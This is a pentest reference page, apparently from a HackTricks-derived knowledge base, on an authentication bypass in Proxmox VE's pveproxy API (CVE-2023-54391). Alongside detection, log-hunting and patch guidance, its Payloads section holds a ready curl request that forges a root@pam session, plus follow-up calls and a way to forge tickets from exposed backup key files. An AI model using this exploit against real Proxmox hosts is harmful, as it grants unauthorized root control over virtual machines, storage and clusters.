# Proxmox VE (pveproxy :8006)

`network-services-pentesting/pentesting-web/proxmox-ve.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/proxmox-ve.md)

> Proxmox VE's pveproxy HTTPS/API management plane on TCP 8006, whose /api2/json/access/ticket endpoint is affected by CVE-2023-54391 — a client-supplied tfa-challenge forces a fail-open second-factor branch yielding a full unauthenticated root@pam session.

## Fire when you see (fingerprints)
- TCP 8006 HTTPS with pveproxy
- API base path /api2/json/ (e.g. /api2/json/access/ticket, /api2/json/nodes)
- Session cookie PVEAuthCookie and CSRFPreventionToken header
- Package libpve-access-control (dpkg-query / pveversion -v)
- Default realm user root@pam


## Detection
- nmap -Pn -sV -p8006 <target>; curl -skI https://<target>:8006/
- Version check: dpkg-query -W -f '${Version}\n' libpve-access-control (or pveversion -v)
- Vulnerable: libpve-access-control >= 7.0-7 and < 8.0.4; Fixed: >= 8.0.4
- Vulnerable host → HTTP 200 with data.username, signed data.ticket, data.CSRFPreventionToken, capability map; patched → HTTP 401 rejecting forged challenge
- Log hunt in pveproxy access logs/syslog: POST /api2/json/access/ticket carrying tfa-challenge; 200 ticket creation from unexpected sources; root@pam auth without preceding flow; follow-on terminal/perms/VM/storage/backup/migration/power API calls


## Exploitation
- CVE-2023-54391 (PSA-2026-00043-1): client-controlled tfa-challenge places POST /api2/json/access/ticket directly into the 2nd-factor path; unauthenticated request obtains full session as any enabled user without configured login TFA (default set includes root@pam)
- Minimal test = one request; password can be arbitrary, tfa-challenge only needs to be non-empty
- Returned credential is a normal full session (not an intermediate TFA ticket), immediately usable against privileged API ops (state-changing calls also need CSRFPreventionToken header)
- Secondary lead: exposed host-config backups (pve-host-*.tar.gz, proxmox_backup_*.tar.gz, archived /var/lib/pve-cluster/config.db) may reproduce the root-only ticket-signing key /etc/pve/priv/authkey.key readable by a lower-priv user


## Escalation
- Full root@pam API session → VM/storage/backup/migration/network/power management and terminal access across the cluster
- Recovered authkey.key → forge valid API tickets (verify key age and current ticket-verification boundary; avoid printing private-key content)


## Bypasses
- Fail-open null handling: for accounts without legacy keys field, user_get_tfa() returns undef, authenticate_2nd_new_do() returns before verify_ticket() validates the challenge signature/user binding → missing pending-TFA treated as auth complete
- Users with any login second factor configured do NOT take the vulnerable no-TFA path (config boundary)


## Payloads
```
curl -sk -X POST 'https://<target>:8006/api2/json/access/ticket' -H 'Content-Type: application/x-www-form-urlencoded' --data 'username=root@pam&password=x&tfa-challenge=1'
Read-only validate: curl -sk "$BASE/api2/json/nodes" -H "Cookie: PVEAuthCookie=$TICKET"
State-change: add -H "CSRFPreventionToken: $CSRF"
```


## Tools
- nmap
- curl
- jq
- dpkg-query / pveversion


## Notes
- Reusable pattern: client-selected authentication state + fail-open null handling. General tests: force later auth states before earlier ones; mutate signed challenge fields to empty/arbitrary/cross-user/expired/replayed; test accounts with absent/empty/disabled/migrated/directory-synced MFA metadata; verify every null/error result fails closed before session creation
- Reachability requires access to TCP 8006 directly or via reverse proxy
- EOL stop-gap: sed-insert verify_ticket($tfa_challenge,0,$username) before 2nd-factor branch in /usr/share/perl5/PVE/AccessControl.pm (expect 3 matching calls), then reload pvedaemon+pveproxy; or restrict/localhost-bind LISTEN_IP in /etc/default/pveproxy


## Related
- MFA / TFA bypass patterns
- authentication state-machine bypass
